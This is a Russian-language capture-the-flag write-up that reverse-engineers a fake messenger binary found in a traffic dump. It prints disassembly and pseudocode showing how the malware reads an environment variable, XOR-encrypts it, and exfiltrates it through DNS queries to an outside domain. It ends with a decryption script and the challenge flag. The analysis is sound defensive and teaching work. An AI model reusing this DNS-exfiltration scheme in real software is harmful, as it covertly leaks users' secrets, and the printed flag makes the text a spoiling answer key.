<div align="center">

# Corporate Leak

[![Difficulty](https://img.shields.io/badge/Difficulty-Hard-000000?style=for-the-badge&logoColor=ff0000)]()[![Category](https://img.shields.io/badge/Forensics-000000?style=for-the-badge&logoColor=ff0000)]()[![Category](https://img.shields.io/badge/Reversing-000000?style=for-the-badge&logoColor=ff0000)]()

</div> <br/>

## `./recon`

Легенда: сотрудник компании скачал мессенджер MAX с непонятного сайта — и, видимо, что-то утекло

На руках дамп трафика. Открыли его в Wireshark и посмотрели иерархию протоколов

```text
Statistics → Protocol Hierarchy

http        — передача файлов
dns         — ~60 запросов, среди них странные длинные имена
tcp,tls     — остальной фон
```

Выгрузили все объекты из HTTP:

```bash
tshark -r corporate_leak.pcapng --export-objects http,./http_objects/

ls ./http_objects/
flag.png  windows  ...
```

<br/>

## `./files`

В дампе нашлась отправка картинки `flag.png`. Достали и прогнали стандартные проверки

```bash
exiftool flag.png
strings flag.png | grep -i flag
```

Ничего — стеганом и текстом не пахло. Пошли дальше

В объектах HTTP также лежал файл `windows` — явно та самая "программа с непонятного сайта". Это главный артефакт таски

<br/>

## `./malware`

```bash
file windows

windows: PE32+ executable (GUI) x86-64, for MS Windows
```

Крошечный PE (4 КБ), без CRT — собран руками, можно читать дизасм как учебник

Дизассемблируем и смотрим импорты:

```bash
objdump -d windows > windows.txt
objdump -x windows | grep -A4 "DLL Name"

DLL Name: KERNEL32.dll
    ExitProcess
    GetEnvironmentVariableA
DLL Name: DNSAPI.dll
    DnsQuery_A
    DnsFree
```

Всего 4 импорта. Уже по списку виден замысел: *читаем переменную окружения → делаем DNS-запрос → выходим*. Смотрим секции с данными

<br/>

## `./reversing`

Все константы лежат в `.rdata` и `.data`. Смотрим их дампом

```bash
objdump -s -j .rdata windows
objdump -s -j .data windows
```

```text
.data @0xc00:
 1c 16 1b 1d ...                      ; 4 байта — что-то зашифровано

.rdata @0x830:
 78 6e 2d 2d ... "xn--80aacme6cggkk.xn--p1ai"   ; домен!
.rdata @0x850:
 6d 2a 91 f0 04 5c c3 88              ; 8 байт — похоже на ключ
.rdata @0x858:
 "0123456789abcdef"                   ; hex-алфавит
```

Что за 4 байта в `.data`? В коде перед их использованием стоит `xor al, 0x5a`:

```asm
140001050: movzx eax, byte ptr [rcx + rbx + 0x3000]  ; байт из .data
140001058: xor   al, 0x5a                            ; расшифровка
```

`1c161b1d ^ 0x5a = "FLAG"` — имя переменной окружения!

<font color="#ff0000">Вот как работает вся малварь</font> — код разбит на 9 простых блоков:

**1. Точка входа** — вызывает main, потом `ExitProcess(eax)`. Больше ничего

**2. Расшифровка имени.** 4 байта из `.data` ксорятся с `0x5A` → строка `"FLAG"`

**3. Чтение секрета.** `GetEnvironmentVariableA("FLAG", buf, 112)` — значение переменной окружения уходит в буфер. Дальше проверки: если длина 0 или больше 111 — тихий выход, иначе имя DNS превысит лимит 253 символа

**4. Шифрование.** Каждый байт значения ксорится с 8-байтовым ключом из `.rdata+0x2050`. Ключ циклический — байт №8 шифруется снова ключом №0 (в коде это `and eax, 0x7`)

```asm
1400010c6: movzx eax, byte ptr [rax + rbx + 0x2050]  ; key[i % 8]
1400010ce: xor   al, byte ptr [rsp + rcx + 0x30]     ; ^ flag[i]
```

**5. Hex-кодирование.** Байт разваливается на две тетрады, каждая превращается в символ через таблицу из `.rdata+0x2058`. На выходе 2 hex-символа на байт

**6. Нарезка на DNS-лейблы.** Константа `0x3e` = 62 — это максимальная длина одного лейбла в DNS! Hex-строка режется на куски по ≤62 символа, между ними вставляется точка `0x2e`, потом проверка `cmp rbx, 0xfd` — полное имя (0xfd = 253) не должно превышать лимит DNS

**7. Путь неудачи** — обнулить все буферы и вернуть 1

**8. Домен.** К имени дописываются 27 байт из `.rdata+0x2030`: `"xn--80aacme6cggkk.xn--p1ai"` (26 символов + ноль)

**9. Отправка.** Финальный вызов:

```asm
140001240: mov   edx, 1              ; тип запроса = 1 = DNS A
140001257: call  0x1400012cb          ; jmp [IAT] → DnsQuery_A
140001268: mov   edx, 1
14000126d: call  0x1400012c5          ; jmp [IAT] → DnsFree
```

Ответ сервера малвари не интересен — он корректно освобождается через `DnsFree`. Утечка уже случилась: секрет улетел в **имени запроса**

После отправки все буферы обнуляются (`rep stosb`) — попытка зачистить следы в памяти

Псевдокод целиком:

```c
name = xor(.data, 0x5A);                        // "FLAG"
len  = GetEnvironmentVariableA(name, val, 112);
if (len == 0 || len > 111) return 1;
for (i = 0; i < len; i++) cipher[i] = val[i] ^ key[i % 8];
hex  = to_hex(cipher);                          // через таблицу из .rdata
dns  = chunks(hex, 62).join(".") + ".xn--80aacme6cggkk.xn--p1ai";
DnsQuery_A(dns, DNS_TYPE_A, 0, NULL, &res, NULL);
if (res) DnsFree(res, 1);
memset(всё, 0);                                 // зачистка
```

<br/>

## `./dns`

Теперь понятно, что искать в дампе. Отфильтровали DNS по домену из `.rdata`:

```text
dns.qname contains "xn--p1ai"
```

Нашли запрос — секрет зашит прямо в имени:

```text
297fd2bb410e99f30019e2833732a4bb1f75fcc47c03b4b81f41a4af612af0 (62 симв — ровно один "кусок")
c6325df9c36a03b3e45953a09e630380dc2b59ec                       (40 симв)
xn--80aacme6cggkk.xn--p1ai
```

102 hex-символа = 51 байт шифротекста

<br/>

## `./decrypt`

Ключ у нас уже есть. Развернули алгоритм в обратную сторону: склеили hex → байты → XOR с ключом по кругу

```python
key  = bytes.fromhex("6d2a91f0045cc388")
data = bytes.fromhex(
    "297fd2bb410e99f30019e2833732a4bb1f75fcc47c03b4b81f41a4af612af0"
    "c6325df9c36a03b3e45953a09e630380dc2b59ec"
)
flag = bytes(b ^ key[i % 8] for i, b in enumerate(data))
print(flag.decode())
```

Флаг получен!

```text
DUCKERZ{m3ss3ng3r_m4x_w0rk5_ev3N_wh3n_pl4y1ng_CTFs}
```
